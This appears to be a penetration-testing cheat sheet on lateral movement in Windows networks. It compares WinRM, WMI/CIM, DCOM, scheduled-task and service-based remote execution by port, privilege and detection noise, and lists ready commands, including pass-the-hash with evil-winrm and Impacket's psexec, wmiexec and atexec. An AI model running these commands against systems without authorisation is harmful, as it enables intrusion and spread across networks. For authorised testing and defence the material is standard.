# Remote Execution

Compare remote execution protocols by ports, requirements, and noise before moving laterally.

---

## Technique Comparison Matrix

| Method | Ports | Requirements | Noise / Artifact |
| :--- | :--- | :--- | :--- |
| **WinRM / PSRemoting** | `5985` / `5986` | Local Admin / `Remote Management Users` | **Low** (native management traffic) |
| **WMI / CIM** | `135` + dynamic RPC | Local Admin | **Low–Medium** (no service binary dropped) |
| **DCOM** (`MMC20.Application`) | `135` + dynamic RPC | Local Admin | **Medium** |
| **Scheduled Tasks (`atexec`)** | `445` / `135` | Local Admin | **Medium** (Event ID `4698`) |
| **SCM (`sc.exe` / `PsExec`)** | `445` / `135` | Local Admin + `ADMIN$` | **High** (creates service, Event ID `7045`) |

---

## 1. WinRM / WinRS / PSRemoting

{% tabs %}
{% tab title="Windows" %}
```cmd
:: Interactive WinRS command shell
winrs -r:<TARGET> cmd
```
```powershell
# 1-to-1 interactive PowerShell session
Enter-PSSession -ComputerName <TARGET>

# 1-to-many execution
Invoke-Command -ScriptBlock { whoami; hostname } -ComputerName (Get-Content .\servers.txt)
Invoke-Command -FilePath C:\AD\Tools\script.ps1 -ComputerName (Get-Content .\servers.txt)
```
{% endtab %}
{% tab title="Linux (Evil-WinRM / NetExec)" %}
```bash
evil-winrm -i <TARGET_IP> -u '<USER>' -p '<PASSWORD>'
evil-winrm -i <TARGET_IP> -u '<USER>' -H '<NTLM_HASH>'
nxc winrm <TARGET_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> -x "whoami"
```
{% endtab %}
{% endtabs %}

---

## 2. WMI / CIM & DCOM

{% tabs %}
{% tab title="Windows" %}
```powershell
# WMI
Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList 'cmd.exe /c <CMD>' -ComputerName <TARGET>

# CIM
Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine='<CMD>'} -ComputerName <TARGET>

# DCOM (MMC20.Application)
$com = [activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application", "<TARGET>"))
$com.Document.ActiveView.ExecuteShellCommand("cmd.exe", $null, "/c <CMD>", "7")
```
{% endtab %}
{% tab title="Linux (Impacket)" %}
```bash
impacket-wmiexec <DOMAIN>/<USER>:'<PASSWORD>'@<TARGET>
impacket-dcomexec -object MMC20 <DOMAIN>/<USER>:'<PASSWORD>'@<TARGET>
```
{% endtab %}
{% endtabs %}

---

## 3. SCM (`sc.exe`) & PsExec / Scheduled Tasks

{% tabs %}
{% tab title="Windows" %}
```cmd
:: Service binary must implement the Windows Service Control Manager interface
sc.exe \\<TARGET> create <SERVICE_NAME> binPath= "C:\Windows\<SERVICE_BIN>.exe" start= auto
sc.exe \\<TARGET> start <SERVICE_NAME>
```
{% endtab %}
{% tab title="Linux (Impacket)" %}
```bash
impacket-psexec <DOMAIN>/<USER>:'<PASSWORD>'@<TARGET>
impacket-smbexec <DOMAIN>/<USER>:'<PASSWORD>'@<TARGET>
impacket-atexec <DOMAIN>/<USER>:'<PASSWORD>'@<TARGET> "whoami"
```
{% endtab %}
{% endtabs %}

